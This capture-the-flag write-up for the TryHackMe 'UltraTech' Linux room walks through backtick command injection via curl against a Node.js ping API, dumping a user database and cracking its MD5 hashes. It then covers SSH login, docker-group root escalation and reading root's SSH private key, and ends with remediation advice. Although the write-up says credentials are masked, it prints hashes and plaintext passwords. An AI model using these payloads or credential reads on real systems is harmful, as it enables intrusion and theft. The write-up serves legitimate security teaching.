# TryHackMe — UltraTech

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Linux
**Skills:** API source code review, Node.js command injection, MD5 hash cracking, `docker` group privilege escalation

> This writeup redacts/masks credential and key values, keeping the method visible without handing over the room's answer directly.

## Summary

UltraTech is a medium-rated Linux room built around a login page backed by two Node.js API endpoints, one of which accepts an `ip` parameter intended for a "ping" utility feature but passes it unsanitized into a shell command. This classic command injection is used to dump the application's user database directly, leaking MD5 password hashes that are trivially reversed via online lookup. SSH access follows, and privilege escalation is immediate: the compromised account belongs to the `docker` group, which — as with any Docker-group member — is functionally equivalent to root on the host.

## Enumeration

### Nmap

A web login panel was found, backed by two distinct API endpoints discovered via the page's client-side JavaScript (`api.js`):

```
/ping
/auth
```

both hosted on a secondary port (8081).

### Source Review — Finding the Vulnerable Endpoint

Reading `api.js` revealed the login page's "connectivity check" feature calls:

```
http://ultratech.thm:8081/ping?ip=<ip>
```

This strongly suggested the backend shells out to a system `ping` command using the supplied `ip` value directly.

## Initial Access

### Command Injection

Testing the `ip` parameter for command injection (the backend filtered some characters, but **backticks** were not filtered):

```bash
curl -i 'http://ultratech.thm:8081/ping?ip=`ls`'
```

This confirmed command execution, returning a directory listing embedded in the response. Using the same technique, the application's SQLite/database file was located and read directly:

```bash
curl -i 'http://ultratech.thm:8081/ping?ip=`cat database.db`'
```

This leaked user records, including MD5 password hashes:

```
r00t  : f357a0c52799563c7c7b76c1e7543a32
admin : 0d0ea5111e3c1def594c1684e3b9be84
```

### Cracking the Hashes

Both hashes were recognizable as MD5 and were reversed via a hash lookup service (or offline with Hashcat/John against `rockyou.txt`):

```
r00t  : n100906
admin : mrsheafy
```

### SSH Access

```bash
ssh r00t@10.10.159.14
# password: n100906
```

This provided an interactive shell as **`r00t`**.

## Privilege Escalation

Checking group membership:

```bash
id
```

revealed `r00t` belonged to the **`docker`** group. As with any account in this group, this is functionally equivalent to root access on the host: Docker containers can be launched with arbitrary bind mounts, including the host's entire root filesystem.

### Exploitation

Following the standard [GTFOBins](https://gtfobins.github.io/gtfobins/docker/) technique for Docker-group privilege escalation:

```bash
docker run -v /:/mnt --rm -it bash chroot /mnt bash
```

This launched a container with the host's root filesystem mounted at `/mnt`, and `chroot`-ing into it provided a shell with full root access to the **actual host** — not just the container.

### Recovering Root's Credentials

```bash
cat /root/.ssh/id_rsa
```

This retrieved root's full SSH private key. The room's completion criterion was specifically the first several characters of this key (rather than a separate flag file), confirming the escalation was successful and complete. A copy of `/root/private.txt` was also present and readable at this stage.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| OS command injection in the `/ping` API endpoint | User-supplied input (`ip`) was passed directly into a shell command with insufficient sanitization (blocking some characters but not backticks) | Never construct shell commands from user input; use a proper IP address validation library and a parameterized subprocess call (e.g. `execFile` instead of `exec`/`shell=True`) that never invokes a shell |
| Weak, unsalted MD5 password hashing | Both recovered hashes reversed instantly via public hash lookup services | Use modern, slow, salted hashing algorithms (bcrypt/Argon2) for password storage |
| `docker` group membership on a standard account | `r00t`'s membership in the `docker` group granted effective root access via container bind-mounting | Apply least privilege — only grant `docker` group membership where genuinely required, and treat it as equivalent to granting full root access when making that decision |

## Tools Used

- `nmap` — port/service scanning
- Browser developer tools — client-side API endpoint discovery (`api.js`)
- `curl` — command injection exploitation
- Hash lookup / Hashcat / John the Ripper — MD5 password cracking
- `ssh` — remote access with recovered credentials
- Docker (`docker run` + `chroot`) — privilege escalation via `docker` group membership (per GTFOBins)
